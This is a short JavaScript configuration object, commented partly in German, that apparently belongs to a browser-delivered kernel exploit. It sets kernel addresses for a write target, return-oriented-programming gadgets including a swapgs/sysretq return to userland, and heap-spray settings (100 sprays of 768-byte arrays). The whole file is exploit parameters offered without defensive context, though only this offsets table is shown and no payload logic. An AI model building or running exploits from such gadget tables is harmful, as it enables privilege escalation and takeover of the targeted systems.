window.KerOffsets = {
    TARGET_WRITE: '0xffffffff81093760', 
    
    // Gadgets
    POP_RAX_RET: '0xffffffff80498da9',
    POP_RBX_RET: '0xffffffff80465641',
    POP_RCX_RET: '0xffffffff804993ba', // NEU: Für Userland RIP
    POP_R11_RET: '0xffffffff81e97eb1', // NEU: Für Userland RFLAGS
    MOV_RBX_RAX_RET: '0xffffffff8048703f', 
    SWAPGS_SYSRETQ: '0xffffffff8045fd14',  
    
    // Spray Einstellungen (Micro-Spray)
    SPRAY_COUNT: 100,     
    // 768 Bytes exakt als Uint8Array
    ARRAY_BYTES: 768    
};
